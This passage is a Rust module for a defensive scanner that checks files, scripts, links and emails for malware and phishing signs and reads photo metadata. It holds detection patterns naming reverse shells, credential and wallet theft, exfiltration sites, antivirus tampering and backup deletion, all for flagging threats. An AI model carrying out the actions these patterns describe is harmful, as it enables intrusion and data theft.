// The file side of the Security and privacy Hand (Bob's security-files.js): look at a download, script, email or
// document without opening or running it, and find (and clean) the hidden details a photo or document carries before
// it is shared. Everything here reads bytes; nothing is run, and Office files are never opened in Office.
//
// The patterns are Bob's JavaScript ones, run through jsre.rs so they match what his match.

use super::jsre::{all, first, test};
use crate::js;
use std::path::Path;

pub use super::office_hand::ext_of;

/// One sign: how bad (1 worth knowing, 2 suspicious, 3 dangerous) and what it means.
#[derive(Debug, Clone, PartialEq)]
pub struct Sign {
    pub level: u8,
    pub says: String,
}

/// One hidden detail: how personal (as for signs), what it is and what it says.
#[derive(Debug, Clone, PartialEq)]
pub struct Found {
    pub level: u8,
    pub what: String,
    pub value: String,
}

fn sign(level: u8, says: impl Into<String>) -> Sign {
    Sign { level, says: says.into() }
}

fn found(level: u8, what: impl Into<String>, value: impl Into<String>) -> Found {
    Found { level, what: what.into(), value: value.into() }
}

/// Bytes as Node's latin1 reads them: one character each.
pub fn latin1(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

fn latin1_at(b: &[u8], from: usize, to: usize) -> String {
    let to = to.min(b.len());
    if from >= to {
        return String::new();
    }
    latin1(&b[from..to])
}

fn utf16le(b: &[u8]) -> String {
    let units: Vec<u16> = b.chunks_exact(2).map(|p| u16::from_le_bytes([p[0], p[1]])).collect();
    String::from_utf16_lossy(&units)
}

fn base(p: &str) -> String {
    Path::new(p).file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default()
}

// ---------------------------------------------------------------- what a file really is

/// SAME: endings that are the same kind inside.
pub fn same(kind: &str) -> &'static [&'static str] {
    match kind {
        "exe" => &["exe", "dll", "scr", "com", "sys", "cpl", "ocx", "msstyles"],
        "zip" => &["zip", "docx", "xlsx", "pptx", "docm", "xlsm", "pptm", "jar", "apk", "odt", "ods", "odp", "epub", "vsix", "nupkg", "appx", "msix", "xpi", "crx", "kmz", "cbz", "3mf"],
        "ole" => &["doc", "xls", "ppt", "msi", "msg", "pub", "vsd", "dot", "xlt", "pps"],
        "jpg" => &["jpg", "jpeg", "jfif"],
        "mp4" => &["mp4", "m4a", "m4v", "mov", "3gp", "heic", "avif"],
        "iso" => &["iso", "img"],
        _ => &[],
    }
}

const RUNNABLE: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "msi", "lnk", "cpl", "jar", "reg", "iso", "img", "vhd", "vhdx", "chm", "appx", "msix", "url", "scf", "xll", "one"];
pub const SCRIPT_EXT: &[&str] = &["ps1", "psm1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "hta", "sh", "py", "reg", "url", "html", "htm", "svg", "txt"];

/// realKind: (kind, what it is in words) from the first bytes.
pub fn real_kind(head: &[u8]) -> (&'static str, &'static str) {
    let b = head;
    if b.len() < 8 {
        return ("tiny", "almost empty");
    }
    let s = |a: usize, z: usize| latin1_at(b, a, z);
    let be32 = u32::from_be_bytes([b[0], b[1], b[2], b[3]]);
    let le32 = u32::from_le_bytes([b[0], b[1], b[2], b[3]]);
    let magic: [(&str, bool, &str); 15] = [
        ("exe", b[0] == 0x4d && b[1] == 0x5a, "a Windows program (exe/dll)"),
        ("zip", b[0] == 0x50 && b[1] == 0x4b && b[2] == 3 && b[3] == 4, "a zip (also how docx/xlsx/pptx/jar/apk files are built)"),
        ("ole", be32 == 0xd0cf_11e0, "an old-style Office or installer file (doc/xls/ppt/msi/msg)"),
        ("pdf", s(0, 5) == "%PDF-", "a PDF"),
        ("png", be32 == 0x8950_4e47, "a PNG picture"),
        ("jpg", b[0] == 0xff && b[1] == 0xd8 && b[2] == 0xff, "a JPG picture"),
        ("gif", s(0, 4) == "GIF8", "a GIF"),
        ("webp", s(0, 4) == "RIFF" && s(8, 12) == "WEBP", "a WebP picture"),
        ("rar", s(0, 4) == "Rar!", "a RAR archive"),
        ("7z", b[0] == 0x37 && b[1] == 0x7a && b[2] == 0xbc && b[3] == 0xaf, "a 7-Zip archive"),
        ("lnk", le32 == 0x4c && b[4] == 0x01 && b[5] == 0x14, "a Windows shortcut (.lnk)"),
        ("elf", be32 == 0x7f45_4c46, "a Linux program"),
        ("iso", b.len() > 0x8006 && s(0x8001, 0x8006) == "CD001", "a disc image (ISO)"),
        ("rtf", s(0, 5) == "{\\rtf", "a Rich Text document"),
        ("mp4", s(4, 8) == "ftyp", "a video or sound file (MP4 family)"),
    ];
    if let Some((k, _, says)) = magic.iter().find(|m| m.1) {
        return (k, says);
    }
    let text = &b[..b.len().min(4096)];
    let bin = text.iter().filter(|&&c| c < 9 || (c > 13 && c < 32)).count();
    if (bin as f64) < text.len() as f64 * 0.02 {
        ("text", "plain text (a script, page or document)")
    } else {
        ("data", "some other kind of data")
    }
}

/// nameTricks: tricks in a file's name.
pub fn name_tricks(file: &str) -> Vec<String> {
    let name = base(file);
    let mut out = Vec::new();
    if name.chars().any(|c| matches!(c, '\u{202e}' | '\u{202d}' | '\u{200e}' | '\u{200f}' | '\u{2066}'..='\u{2069}')) {
        out.push("its name has a hidden right-to-left character, a trick to make \"exe\" look like \"txt\" or \"pdf\"".to_string());
    }
    let low = name.to_lowercase();
    let parts: Vec<&str> = low.split('.').collect();
    if parts.len() > 2 {
        let (last, before) = (parts[parts.len() - 1], parts[parts.len() - 2]);
        if RUNNABLE.contains(&last) && test(r"^(pdf|docx?|xlsx?|pptx?|jpe?g|png|txt|mp[34]|zip|rtf)$", "", before) {
            out.push(format!("it has a double ending (\".{before}.{last}\"): it pretends to be a {before} but is really a .{last}"));
        }
    }
    if test(r"\s{5,}", "", &name) {
        out.push("its name has a long run of spaces, often used to push the real ending out of sight".to_string());
    }
    out
}

/// Where Windows noted a download came from ("Mark of the Web", a hidden stream beside the file).
#[derive(Debug, Clone, PartialEq)]
pub struct Motw {
    pub zone: i64,
    pub from: String,
    pub page: String,
    pub says: &'static str,
}

/// markOfTheWeb: Windows only (`win`); None anywhere else or when there is no note.
pub fn mark_of_the_web(file: &Path, win: bool) -> Option<Motw> {
    if !win {
        return None;
    }
    let mut p = file.as_os_str().to_owned();
    p.push(":Zone.Identifier");
    let t = String::from_utf8_lossy(&std::fs::read(Path::new(&p)).ok()?).into_owned();
    Some(read_zone(&t))
}

/// The Zone.Identifier stream's words.
pub fn read_zone(t: &str) -> Motw {
    let grab = |key: &str| first(&format!("{key}=(.+)"), "", t).and_then(|m| m.get(1).cloned().flatten()).map(|(_, v)| js::trim(v.trim_end_matches('\0')).to_string()).unwrap_or_default();
    let zone = first(r"ZoneId=(\d)", "", t).and_then(|m| m.get(1).cloned().flatten()).and_then(|(_, v)| v.parse::<i64>().ok()).unwrap_or(-1);
    let says = match zone {
        0 => "this computer",
        1 => "your local network",
        2 => "a trusted site",
        3 => "the internet",
        4 => "a restricted (blocked) site",
        _ => "somewhere unknown",
    };
    Motw { zone, from: grab("HostUrl"), page: grab("ReferrerUrl"), says }
}

// ---------------------------------------------------------------- scripts and pasted commands

/// SCRIPT_SIGNS: (JS pattern, its flags, how bad, what it means in plain words).
pub const SCRIPT_SIGNS: &[(&str, &str, u8, &str)] = &[
    (r"-(e|ec|en|enc|enco|encodedcommand)\s+[A-Za-z0-9+/=]{20,}", "i", 3, "runs a PowerShell command hidden in scrambled (Base64) text"),
    (r"\b(Invoke-WebRequest|iwr|Invoke-RestMethod|irm|DownloadString|DownloadFile|DownloadData|Net\.WebClient|Start-BitsTransfer|bitsadmin\s+\/transfer|certutil\s.*-urlcache|curl(\.exe)?\s+-|wget\s+http)\b", "i", 2, "downloads something from the internet"),
    (r"\b(IEX|Invoke-Expression)\b|\|\s*iex\b|\.Invoke\(\)|ExecuteGlobal|\beval\s*\(", "i", 2, "runs text as code (often code it just downloaded or unscrambled)"),
    (r"(curl|wget)[^|\n]*\|\s*(ba|z)?sh\b|\b(irm|iwr)\b[^|\n]*\|\s*iex", "i", 3, "downloads a script and runs it in one go, without you seeing it"),
    (r"-w(in|indowstyle)?\s+h(idden)?\b|-WindowStyle\s+Hidden|\bvbHide\b|,\s*0\s*,\s*(true|false)\s*\)", "i", 2, "hides its window"),
    (r"-(ep|exec|executionpolicy)\s+bypass|-nop\b|-noprofile\b.*-w", "i", 1, "skips PowerShell's safety setting"),
    (r"Set-MpPreference|Add-MpPreference|DisableRealtimeMonitoring|DisableBehaviorMonitoring|ExclusionPath|ExclusionProcess|\bamsi(utils|InitFailed|ScanBuffer)\b", "i", 3, "tries to switch off or blind the antivirus"),
    (r"vssadmin\s+delete|wbadmin\s+delete|shadowcopy\s+delete|bcdedit[^\n]*recoveryenabled\s+no|cipher\s+\/w", "i", 3, "deletes backups or restore points (ransomware does this first)"),
    (r"CurrentVersion\\Run|schtasks(\.exe)?\s+\/create|Register-ScheduledTask|New-ScheduledTask|\\Start Menu\\Programs\\Startup|New-Service|sc(\.exe)?\s+create", "i", 2, "sets itself up to start with Windows"),
    (r"\b(mshta|regsvr32|rundll32|installutil|cmstp|msbuild|wmic\s+process\s+call\s+create|forfiles|pcalua)\b", "i", 2, "uses a built-in Windows tool that malware borrows to run code"),
    (r"Login Data|\\Cookies|Local State|Web Data|wallet\.dat|\.kdbx|\blsass\b|mimikatz|sekurlsa|Get-Credential|\\Microsoft\\Protect\\|logins\.json|key4\.db", "i", 3, "goes after saved passwords, browser cookies or crypto wallets"),
    (r"discord(app)?\.com\/api\/webhooks|api\.telegram\.org\/bot|pastebin\.com\/raw|ngrok\.io|transfer\.sh|anonfiles", "i", 3, "sends things to (or fetches from) a chat app or paste site, a common way to steal data"),
    (r"Net\.Sockets\.TCPClient|\bnc(at)?(\.exe)?\s+(-e|-c)|\/dev\/tcp\/|reverse.?shell", "i", 3, "opens a remote control connection (a \"reverse shell\")"),
    // Lightsmith: "your computer" where Bob's said "your replicant matrix".
    (r"xmrig|stratum\+tcp|cryptonight|coinhive|minerd", "i", 3, "mines cryptocurrency with your computer"),
    (r"netsh\s+advfirewall\s+set[^\n]*state\s+off|Set-NetFirewallProfile[^\n]*-Enabled\s+(False|0)", "i", 3, "switches the firewall off"),
    (r"\[char\]\s*\d+\s*\+|-join\s*\(|FromBase64String|-bxor|\[Convert\]::|\w`\w`\w|\^[a-z]\^[a-z]|[A-Za-z0-9+/]{300,}={0,2}", "i", 2, "scrambles its own text so you can't easily read what it does"),
    (r"WScript\.Shell|Shell\.Application|ADODB\.Stream|MSXML2\.(Server)?XMLHTTP|WinHttp\.WinHttpRequest|CreateObject\(", "i", 1, "drives Windows from a script (normal in admin scripts, common in malware)"),
    (r"Remove-Item[^\n]*-Recurse[^\n]*-Force|rd\s+\/s\s+\/q|del\s+\/[fsq]|format\s+[a-z]:", "i", 2, "deletes files or folders in bulk"),
    (r#"reg(\.exe)?\s+(add|delete)|Set-ItemProperty\s+-Path\s+['"]?HK"#, "i", 1, "changes the registry"),
    (r"(I am not a robot|verify (that )?you are (a )?human|press\s+(the\s+)?win(dows)?\s*(key)?\s*\+\s*r|paste (it|this) (into|in) (the )?(run|terminal|powershell)|ctrl\s*\+\s*v)", "i", 3, "a fake \"prove you're human\" trick that gets you to paste a command into Windows yourself"),
];

/// decodeEncoded: a Base64 PowerShell command, unscrambled for reading only (never run).
pub fn decode_encoded(text: &str) -> String {
    let Some(m) = first(r"-(?:e|ec|en|enc|enco|encodedcommand)\s+([A-Za-z0-9+/=]{20,})", "i", text) else { return String::new() };
    let Some((_, b64)) = m.get(1).cloned().flatten() else { return String::new() };
    let s = utf16le(&crate::crypto::base64_decode(&b64));
    if test(r"[\x20-\x7e]{8,}", "", &s) {
        js::slice(&s.replace('\0', ""), 600)
    } else {
        String::new()
    }
}

/// What scanScript found.
#[derive(Debug, Clone, Default)]
pub struct Scanned {
    pub found: Vec<Sign>,
    pub decoded: String,
    pub urls: Vec<String>,
}

/// scanScript: the signs in a script or pasted command, the scrambled part decoded, and the addresses inside.
pub fn scan_script(text: &str) -> Scanned {
    let mut found: Vec<Sign> = SCRIPT_SIGNS.iter().filter(|(re, fl, _, _)| test(re, fl, text)).map(|(_, _, l, s)| sign(*l, *s)).collect();
    let decoded = decode_encoded(text);
    if !decoded.is_empty() {
        for (re, fl, level, says) in SCRIPT_SIGNS {
            if test(re, fl, &decoded) && !found.iter().any(|f| f.says == *says) {
                found.push(sign(*level, format!("{says} (inside the scrambled part)")));
            }
        }
    }
    let mut urls: Vec<String> = Vec::new();
    for m in all(r#"https?:\/\/[^\s'"<>)]+"#, "gi", text).into_iter().take(10) {
        if let Some(Some((_, u))) = m.first().cloned() {
            if !urls.contains(&u) {
                urls.push(u);
            }
        }
    }
    found.sort_by(|a, b| b.level.cmp(&a.level));
    Scanned { found, decoded, urls }
}

// ---------------------------------------------------------------- links

const SHORTENERS: &str = r"^(bit\.ly|tinyurl\.com|t\.co|goo\.gl|ow\.ly|is\.gd|buff\.ly|rebrand\.ly|cutt\.ly|rb\.gy|shorturl\.at|t\.ly|tiny\.cc|lnkd\.in|s\.id|qrco\.de)$";
pub const BRANDS: &[&str] = &["paypal", "microsoft", "office365", "outlook", "apple", "icloud", "google", "gmail", "amazon", "netflix", "facebook", "instagram", "whatsapp", "steam", "steamcommunity", "epicgames", "discord", "github", "dropbox", "docusign", "linkedin", "ebay", "coinbase", "binance", "metamask", "interac", "canadapost", "purolator", "fedex", "ups", "dhl", "usps", "rbc", "royalbank", "tdbank", "scotiabank", "bmo", "cibc", "desjardins", "atb", "servus", "tangerine", "simplii", "canada", "cra-arc", "servicecanada", "telus", "rogers", "bell", "shaw", "koodo", "fido", "chase", "wellsfargo", "bankofamerica", "roblox", "playstation", "xbox", "nintendo", "adobe", "zoom", "wise", "venmo", "cashapp"];

/// registrable: the part of a host name that was bought (a.b.example.com -> example.com, example.co.uk stays).
pub fn registrable(host: &str) -> String {
    let low = host.to_lowercase();
    let low = low.strip_suffix('.').unwrap_or(&low);
    let parts: Vec<&str> = low.split('.').collect();
    if parts.len() <= 2 {
        return parts.join(".");
    }
    let (a, b) = (parts[parts.len() - 2], parts[parts.len() - 1]);
    let n = if js::len16(b) == 2 && test(r"^(co|com|org|net|gov|ac|edu|gc|qc|on|ab|bc|ne)$", "", a) { 3 } else { 2 };
    parts[parts.len() - n..].join(".")
}

fn lev(a: &str, b: &str) -> usize {
    let a: Vec<u16> = a.encode_utf16().collect();
    let b: Vec<u16> = b.encode_utf16().collect();
    let mut d: Vec<Vec<usize>> = (0..=a.len()).map(|i| std::iter::once(i).chain(std::iter::repeat_n(0, b.len())).collect()).collect();
    for j in 1..=b.len() {
        d[0][j] = j;
    }
    for i in 1..=a.len() {
        for j in 1..=b.len() {
            d[i][j] = (d[i - 1][j] + 1).min(d[i][j - 1] + 1).min(d[i - 1][j - 1] + usize::from(a[i - 1] != b[j - 1]));
        }
    }
    d[a.len()][b.len()]
}

/// lookalike: a host name dressed up as a known brand's.
pub fn lookalike(host: &str) -> Option<String> {
    let reg = registrable(host);
    let label = reg.split('.').next().unwrap_or("").to_string();
    let bare = label.strip_prefix("xn--").unwrap_or(&label).to_string();
    let plain = bare.replace('0', "o").replace('1', "l").replace("rn", "m").replace("vv", "w").replace('3', "e").replace('5', "s").replace('$', "s");
    for b in BRANDS {
        if label == *b {
            return None; // the real name (the ending is checked by the user's eyes)
        }
        if plain == *b {
            return Some(format!("\"{reg}\" swaps letters to look like {b}"));
        }
        if b.len() >= 5 && lev(&label, b) == 1 {
            return Some(format!("\"{reg}\" is one letter off {b}"));
        }
        let e = b.replace('-', "\\-");
        if b.len() >= 4 && js::len16(&plain) > b.len() && test(&format!(r"(^|[-.]){e}([-.]|$)|^{b}[a-z]*-|-{b}$"), "", &plain) {
            // Bob 1.5.49: a brand that only shows up after undoing swapped letters (paypa1-login) is a deliberate disguise.
            if plain != bare {
                return Some(format!("\"{reg}\" hides {b} in its name with swapped letters (like 1 for l), a classic fake"));
            }
            return Some(format!("\"{reg}\" puts {b} in its name, which may not be {b}'s own site (scammers do this a lot; some real ones do too)"));
        }
    }
    None
}

/// What linkSigns says about a link.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Link {
    pub url: String,
    /// Not a web address it can read: why.
    pub bad: String,
    pub host: String,
    pub site: String,
    pub signs: Vec<Sign>,
}

/// linkSigns: what a link's address gives away.
pub fn link_signs(url: &str) -> Link {
    use super::web::Url;
    let Some(u) = Url::parse(js::trim(url)) else { return Link { url: url.to_string(), bad: "not a web address I can read".into(), ..Default::default() } };
    let host = u.hostname().to_lowercase();
    let shown = Url::parse(&format!("http://{host}")).map(|x| x.hostname().to_string()).unwrap_or_else(|| host.clone());
    let mut signs = Vec::new();
    if u.protocol() == "http:" {
        signs.push(sign(1, "not encrypted (http, not https)"));
    }
    if test(r"^\d+\.\d+\.\d+\.\d+$|^\[", "", &host) {
        signs.push(sign(2, "goes to a bare number address instead of a name"));
    }
    if host.split('.').any(|p| p.starts_with("xn--")) {
        signs.push(sign(2, "uses look-alike letters from other alphabets (punycode)"));
    }
    let href = u.href();
    let before_q = href.split('?').next().unwrap_or("");
    let auth = super::jsre::replace(r"^https?:\/\/", "", before_q, "");
    if auth.split('/').next().unwrap_or("").contains('@') {
        signs.push(sign(3, "has an @ before the real address, a trick to hide where it goes"));
    }
    if test(SHORTENERS, "i", &host) {
        signs.push(sign(1, "is a short link, so the real place is hidden until it is followed"));
    }
    if host.split('.').count() > 4 {
        signs.push(sign(1, "has a long chain of sub-names, sometimes used to bury the real site name"));
    }
    if let Some(look) = lookalike(&host) {
        signs.push(sign(if look.contains("puts ") { 2 } else { 3 }, look));
    }
    if test(r"\.(zip|mov|top|xyz|click|country|gq|tk|ml|cf|ga|rest|cam|icu|sbs|cfd)$", "i", &host) {
        signs.push(sign(1, format!("ends in .{}, an ending scammers use a lot (not proof)", host.split('.').next_back().unwrap_or(""))));
    }
    if test(r"(login|signin|verify|account|secure|update|wallet|unlock|confirm|reset)[-.]", "i", &host) {
        signs.push(sign(1, "has words like login or verify in the site name itself"));
    }
    if test(r"\.(exe|scr|msi|bat|cmd|ps1|vbs|js|hta|iso|img|lnk|zip|rar|7z)(\?|$)", "i", u.pathname()) {
        signs.push(sign(2, format!("downloads a .{} file", u.pathname().split('.').next_back().unwrap_or(""))));
    }
    signs.sort_by(|a, b| b.level.cmp(&a.level));
    Link { url: href, bad: String::new(), host, site: registrable(&shown), signs }
}

// ---------------------------------------------------------------- emails (.eml or pasted with headers)

/// The first blank line (`/\r?\n\r?\n/`): where it starts and ends.
fn blank_line(s: &str) -> Option<(usize, usize)> {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() {
        let mut j = i;
        if b[j] == b'\r' {
            j += 1;
        }
        if b.get(j) == Some(&b'\n') {
            j += 1;
            if b.get(j) == Some(&b'\r') {
                j += 1;
            }
            if b.get(j) == Some(&b'\n') {
                return Some((i, j + 1));
            }
        }
        i += 1;
    }
    None
}

fn unfold(head: &str) -> String {
    super::jsre::replace(r"\r?\n[ \t]+", "g", head, " ")
}

/// header: every value of a header, in order.
fn header(h: &str, name: &str) -> Vec<String> {
    let want = format!("{}:", name.to_lowercase());
    h.split(['\n', '\r', '\u{2028}', '\u{2029}'])
        .filter(|l| l.len() >= want.len() && l.is_char_boundary(want.len()) && l[..want.len()].to_lowercase() == want)
        .map(|l| js::trim(&l[want.len()..]).to_string())
        .collect()
}

fn qp(s: &str) -> String {
    let s = super::jsre::replace(r"=\r?\n", "g", s, "");
    let mut out = String::new();
    let c: Vec<char> = s.chars().collect();
    let mut i = 0;
    while i < c.len() {
        if c[i] == '=' && i + 2 < c.len() + 0 && c[i + 1].is_ascii_hexdigit() && c.get(i + 2).is_some_and(char::is_ascii_hexdigit) {
            let n = u32::from_str_radix(&format!("{}{}", c[i + 1], c[i + 2]), 16).unwrap_or(0);
            out.push(char::from_u32(n).unwrap_or('\u{fffd}'));
            i += 3;
        } else {
            out.push(c[i]);
            i += 1;
        }
    }
    out
}

fn email_domain(s: &str) -> String {
    first(r"@([A-Za-z0-9.-]+)", "", s).and_then(|m| m.get(1).cloned().flatten()).map(|(_, d)| d.to_lowercase()).unwrap_or_default()
}

fn decode_words(s: &str) -> String {
    let re = super::jsre::js(r"=\?([^?]+)\?([BQ])\?([^?]*)\?=", "gi");
    let mut out = String::new();
    let mut last = 0;
    for caps in re.captures_iter(s).flatten() {
        let m = caps.get(0).unwrap();
        out.push_str(&s[last..m.start()]);
        let enc = caps.get(2).map_or("", |x| x.as_str());
        let txt = caps.get(3).map_or("", |x| x.as_str());
        if enc.eq_ignore_ascii_case("B") {
            out.push_str(&String::from_utf8_lossy(&crate::crypto::base64_decode(txt)));
        } else {
            out.push_str(&qp(&txt.replace('_', " ")));
        }
        last = m.end();
    }
    out.push_str(&s[last..]);
    out
}

fn group1(src: &str, flags: &str, s: &str) -> Option<String> {
    first(src, flags, s).and_then(|m| m.get(1).cloned().flatten()).map(|(_, v)| v)
}

enum Part {
    Text { text: String },
    Attachment { name: String },
}

/// parts: the text and attachments of a MIME message, a level or two deep.
fn parts(raw: &str, depth: usize) -> Vec<Part> {
    let (head, body) = match blank_line(raw) {
        Some((a, z)) => (unfold(&raw[..a]), raw[z..].to_string()),
        None => (unfold(raw), String::new()),
    };
    let ty = header(&head, "Content-Type").into_iter().next().filter(|x| !x.is_empty()).unwrap_or_else(|| "text/plain".into()).to_lowercase();
    let enc = header(&head, "Content-Transfer-Encoding").into_iter().next().unwrap_or_default().to_lowercase();
    let disp = header(&head, "Content-Disposition").into_iter().next().unwrap_or_default();
    let name = decode_words(&group1(r#"filename\*?="?([^";]+)"#, "i", &disp).or_else(|| group1(r#"name="?([^";]+)"#, "i", &ty)).unwrap_or_default());
    if let Some(b) = group1(r#"boundary="?([^";]+)"?"#, "i", &ty) {
        if depth < 4 {
            let sep = format!("--{b}");
            return body.split(sep.as_str()).skip(1).filter(|p| !p.starts_with("--")).flat_map(|p| {
                let p = p.strip_prefix("\r\n").or_else(|| p.strip_prefix('\n')).unwrap_or(p);
                parts(p, depth + 1)
            }).collect();
        }
    }
    if !name.is_empty() || test("attachment", "i", &disp) {
        return vec![Part::Attachment { name: if name.is_empty() { "(no name)".into() } else { name } }];
    }
    let text = if enc == "base64" {
        let clean: String = body.chars().filter(|c| !js::is_js_space(*c)).collect();
        String::from_utf8_lossy(&crate::crypto::base64_decode(&clean)).into_owned()
    } else if enc == "quoted-printable" {
        qp(&body)
    } else {
        body
    };
    vec![Part::Text { text }]
}

/// One link in an email: where it goes, and the words it shows.
#[derive(Debug, Clone, PartialEq)]
pub struct MailLink {
    pub href: String,
    pub shows: String,
}

/// What readEmail found.
#[derive(Debug, Clone, Default)]
pub struct Email {
    pub from: String,
    pub from_domain: String,
    pub subject: String,
    pub date: String,
    pub hops: usize,
    pub spf: String,
    pub dkim: String,
    pub dmarc: String,
    pub links: Vec<MailLink>,
    pub attachments: Vec<String>,
    pub signs: Vec<Sign>,
}

/// readEmail: who an email is really from, its links and attachments, and the warning signs.
pub fn read_email(raw: &str) -> Email {
    let head = unfold(match blank_line(raw) {
        Some((a, _)) => &raw[..a],
        None => raw,
    });
    let one = |n: &str| header(&head, n).into_iter().next().unwrap_or_default();
    let from = decode_words(&one("From"));
    let reply = one("Reply-To");
    let ret = one("Return-Path");
    let auth = format!("{} {}", header(&head, "Authentication-Results").join(" "), header(&head, "ARC-Authentication-Results").join(" "));
    let res = |k: &str| group1(&format!(r"\b{k}=(\w+)"), "i", &auth).map(|v| v.to_lowercase()).unwrap_or_default();
    let every = parts(raw, 0);
    let text = every.iter().filter_map(|p| if let Part::Text { text } = p { (!text.is_empty()).then_some(text.as_str()) } else { None }).collect::<Vec<_>>().join("\n");
    let attachments: Vec<String> = every.iter().filter_map(|p| if let Part::Attachment { name } = p { Some(name.clone()) } else { None }).collect();
    let mut links: Vec<MailLink> = Vec::new();
    for m in all(r#"<a\b[^>]*href\s*=\s*["']([^"']+)["'][^>]*>([\s\S]*?)<\/a>"#, "gi", &text) {
        let g = |i: usize| m.get(i).cloned().flatten().map(|x| x.1).unwrap_or_default();
        let shows = js::trim(&super::jsre::replace(r"\s+", "g", &super::jsre::replace("<[^>]+>", "g", &g(2), ""), " ")).to_string();
        links.push(MailLink { href: g(1).replace("&amp;", "&"), shows });
    }
    let bare = super::jsre::replace("<[^>]+>", "g", &text, " ");
    for m in all(r#"https?:\/\/[^\s"'<>)\]]+"#, "gi", &bare) {
        let u = m.first().cloned().flatten().map(|x| x.1).unwrap_or_default();
        if !links.iter().any(|l| l.href == u) {
            links.push(MailLink { href: u, shows: String::new() });
        }
    }
    let mut signs: Vec<Sign> = Vec::new();
    let fd = email_domain(&from);
    let name = js::trim(&super::jsre::replace("<[^>]*>", "", &from, "").replace('"', "")).to_string();
    if !fd.is_empty() && !reply.is_empty() && !email_domain(&reply).is_empty() && registrable(&email_domain(&reply)) != registrable(&fd) {
        signs.push(sign(2, format!("replies would go to {}, not the sender's {fd}", email_domain(&reply))));
    }
    if !fd.is_empty() && !ret.is_empty() && !email_domain(&ret).is_empty() && registrable(&email_domain(&ret)) != registrable(&fd) {
        signs.push(sign(1, format!("it was really sent through {} (common for newsletters, odd for a bank)", email_domain(&ret))));
    }
    for b in BRANDS {
        if b.len() > 3 && test(&format!(r"\b{b}\b"), "i", &name) && !fd.is_empty() && !fd.contains(b) {
            signs.push(sign(3, format!("the name says \"{name}\" but the address is at {fd}")));
            break;
        }
    }
    if test(r"^(gmail|outlook|hotmail|yahoo|icloud|proton|aol|gmx|mail)\.", "i", &fd) && test(r"(bank|support|security|service|team|billing|account|admin|helpdesk|paypal|microsoft|apple|amazon|canada|cra)", "i", &name) {
        signs.push(sign(2, format!("a company name sending from a free {fd} address")));
    }
    let (spf, dkim, dmarc) = (res("spf"), res("dkim"), res("dmarc"));
    if !spf.is_empty() && !spf.contains("pass") {
        signs.push(sign(2, format!("SPF check: {spf} (the server wasn't allowed to send for that address)")));
    }
    if !dkim.is_empty() && !dkim.contains("pass") {
        signs.push(sign(2, format!("DKIM check: {dkim} (the signature didn't match)")));
    }
    if !dmarc.is_empty() && !dmarc.contains("pass") {
        signs.push(sign(3, format!("DMARC check: {dmarc} (the address may be faked)")));
    }
    for l in &links {
        let ls = link_signs(&l.href);
        let shown_host = first(r"\b([a-z0-9-]+\.)+[a-z]{2,}\b", "i", &l.shows).and_then(|m| m.first().cloned().flatten()).map(|x| x.1);
        if let Some(sh) = shown_host {
            if !ls.site.is_empty() && registrable(&sh.to_lowercase()) != ls.site {
                signs.push(sign(3, format!("a link shows \"{sh}\" but really goes to {}", ls.site)));
            }
        }
        for x in &ls.signs {
            if x.level >= 2 && !signs.iter().any(|y| y.says.contains(&x.says)) {
                signs.push(sign(x.level, format!("a link {}", x.says)));
            }
        }
    }
    for a in &attachments {
        let e = ext_of(a);
        if RUNNABLE.contains(&e.as_str()) || !name_tricks(a).is_empty() {
            signs.push(sign(3, format!("attachment \"{a}\" is a .{e} file that can run code")));
        } else if test(r"^(docm|xlsm|pptm|xls|doc|ppt)$", "", &e) {
            signs.push(sign(2, format!("attachment \"{a}\" is an Office file that can carry macros")));
        } else if test(r"^(zip|rar|7z|html?|svg|pdf)$", "", &e) {
            signs.push(sign(1, format!("attachment \"{a}\" (.{e}) is a common wrapper for tricks; check it before opening")));
        }
    }
    let plain = super::jsre::replace("<[^>]+>", "g", &text, " ");
    let subject_raw = one("Subject");
    let pressure = [
        r"urgent|immediately|within (24|48) hours|final (notice|warning)|account (will be )?(suspended|locked|closed|deactivated)|unusual (sign-?in|activity)",
        r"verify your (account|identity|details)|confirm your (password|details|payment)|update (your )?(billing|payment)",
        r"gift ?cards?|wire transfer|bitcoin|crypto|e-?transfer|refund (is )?(pending|waiting)|you('ve| have) won|lottery|inheritance",
    ];
    let hay = format!("{subject_raw} {plain}");
    let hits = pressure.iter().filter(|re| test(re, "i", &hay)).count();
    if hits > 0 {
        signs.push(sign(if hits > 1 { 2 } else { 1 }, "pushes you to act fast, verify details, or pay in a hard-to-trace way"));
    }
    for f in scan_script(&plain).found.into_iter().filter(|f| f.level >= 3) {
        signs.push(sign(3, f.says));
    }
    signs.sort_by(|a, b| b.level.cmp(&a.level));
    links.truncate(20);
    Email { from, from_domain: fd, subject: decode_words(&subject_raw), date: one("Date"), hops: header(&head, "Received").len(), spf, dkim, dmarc, links, attachments, signs }
}

// ---------------------------------------------------------------- hidden details (metadata)

#[derive(Debug, Clone, PartialEq)]
enum Tag {
    Text(String),
    Num(u32),
    Rats(Vec<f64>),
    Other,
}

#[derive(Debug, Default)]
struct Tiff {
    tags: std::collections::BTreeMap<u16, Tag>,
    gps: Option<std::collections::BTreeMap<u16, Tag>>,
}

fn tiff_tags(buf: &[u8], start: usize, len: usize) -> Tiff {
    let mut out = Tiff::default();
    let end = buf.len().min(start.saturating_add(len));
    if start + 8 > end {
        return out;
    }
    let le = &buf[start..start + 2] == b"II";
    let u16_at = |o: usize| -> Option<u32> { buf.get(o..o + 2).map(|b| u32::from(if le { u16::from_le_bytes([b[0], b[1]]) } else { u16::from_be_bytes([b[0], b[1]]) })) };
    let u32_at = |o: usize| -> Option<u32> { buf.get(o..o + 4).map(|b| if le { u32::from_le_bytes([b[0], b[1], b[2], b[3]]) } else { u32::from_be_bytes([b[0], b[1], b[2], b[3]]) }) };
    let size = |t: u32| -> usize {
        match t {
            1 | 2 | 7 => 1,
            3 => 2,
            4 | 9 => 4,
            5 | 10 => 8,
            _ => 1,
        }
    };
    let read_ifd = |off: u32, into: &mut std::collections::BTreeMap<u16, Tag>| {
        let at = start + off as usize;
        if at + 2 > end {
            return;
        }
        let Some(n) = u16_at(at) else { return };
        for k in 0..n as usize {
            if at + 2 + k * 12 + 12 > end {
                break;
            }
            let e = at + 2 + k * 12;
